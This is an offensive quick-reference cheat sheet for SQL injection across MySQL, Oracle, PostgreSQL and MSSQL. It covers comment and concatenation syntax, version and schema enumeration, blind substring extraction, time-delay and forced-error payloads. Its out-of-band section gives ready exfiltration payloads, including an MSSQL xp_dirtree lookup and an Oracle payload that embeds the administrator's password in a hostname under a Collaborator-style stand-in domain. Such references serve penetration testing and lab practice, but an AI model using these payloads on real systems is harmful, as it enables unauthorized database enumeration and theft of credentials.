# Cross-Database SQL Injection Cheat Sheet

Quick reference for the syntax differences that matter most when you don't know (yet) which database engine is behind an injection point.

## Comments

| DB | Syntax |
|---|---|
| MySQL | `-- ` (note trailing space) or `#` or `/* ... */` |
| Oracle | `--` (no trailing space needed) |
| PostgreSQL | `--` or `/* ... */` |
| MSSQL | `--` or `/* ... */` |

## String concatenation

| DB | Syntax |
|---|---|
| MySQL | `CONCAT('a','b')` |
| Oracle | `'a' \|\| 'b'` |
| PostgreSQL | `'a' \|\| 'b'` |
| MSSQL | `'a' + 'b'` |

## The `FROM` requirement

Oracle requires every `SELECT` to have a `FROM` clause — use `FROM dual` for a query with no real table (e.g. `SELECT 'test' FROM dual`). MySQL, PostgreSQL, and MSSQL all allow a bare `SELECT 'test'`.

## Database version / banner

| DB | Query |
|---|---|
| MySQL | `SELECT @@version` |
| Oracle | `SELECT banner FROM v$version` |
| PostgreSQL | `SELECT version()` |
| MSSQL | `SELECT @@version` |

## Schema/table enumeration (information_schema — works on MySQL/PostgreSQL/MSSQL)

```sql
SELECT table_name FROM information_schema.tables
SELECT column_name FROM information_schema.columns WHERE table_name = 'users'
```

Oracle uses its own data dictionary instead: `all_tables`, `all_tab_columns`.

## Substring extraction (for blind, bit-by-bit exfiltration)

| DB | Syntax |
|---|---|
| MySQL | `SUBSTRING(str, start, length)` |
| Oracle | `SUBSTR(str, start, length)` |
| PostgreSQL | `SUBSTRING(str, start, length)` |
| MSSQL | `SUBSTRING(str, start, length)` |

## Time-delay functions (for blind/time-based injection)

| DB | Syntax |
|---|---|
| MySQL | `SLEEP(10)` |
| Oracle | `dbms_pipe.receive_message(('a'),10)` |
| PostgreSQL | `pg_sleep(10)` |
| MSSQL | `WAITFOR DELAY '0:0:10'` |

## Forced-error tricks (for error-based blind injection)

A conditional forced error (e.g. inside a `CASE WHEN`) is a reliable way to turn a true/false condition into a visible signal when the response otherwise looks identical either way:

| DB | Pattern |
|---|---|
| MySQL | `CASE WHEN (condition) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END` (ambiguous subquery error) |
| Oracle | `CASE WHEN (condition) THEN TO_CHAR(1/0) ELSE NULL END` (divide-by-zero) |
| PostgreSQL | `CASE WHEN (condition) THEN CAST(1/0 AS int) ELSE NULL END` |
| MSSQL | `CASE WHEN (condition) THEN 1/0 ELSE NULL END` |

## Out-of-band (OAST) triggers

Useful when there's no visible response difference, no error, and no reliable timing signal:

- **Oracle:** XXE-style via a crafted `UTL_HTTP` or `UTL_INADDR.get_host_address((SELECT ...))` call, or classic XXE injection through an XML function, forcing a DNS lookup to your Collaborator domain.
- **MSSQL:** `EXEC master..xp_dirtree '\\\\COLLABORATOR-ID.oastify.com\\a'` forces an SMB/DNS lookup.
- **MySQL/PostgreSQL:** fewer built-in OOB primitives by default — usually requires a specific enabled extension/function.

**Exfiltrating data via OOB:** concatenate the extracted value directly into the hostname being looked up, e.g. (Oracle) `'||(SELECT password FROM users WHERE username='administrator')||'.COLLABORATOR-ID.oastify.com'` — the resulting DNS/HTTP interaction's hostname *is* the exfiltrated data; read it straight off the Collaborator interaction log (e.g. the HTTP request's `Host:` header).

## General lessons

- **Always sanity-check your oracle first.** Test a payload with an obviously-true and an obviously-false condition before trusting any blind signal.
- **A clean, non-malicious control request** shows you what "normal failure" looks like, so you can tell a generic-looking response apart from a real signal.
- **UNION failures aren't always about column count** — data type mismatches between your injected value and the target column produce the same symptom.
- **A freshly-generated Collaborator payload beats a reused one** — always generate fresh per attempt.
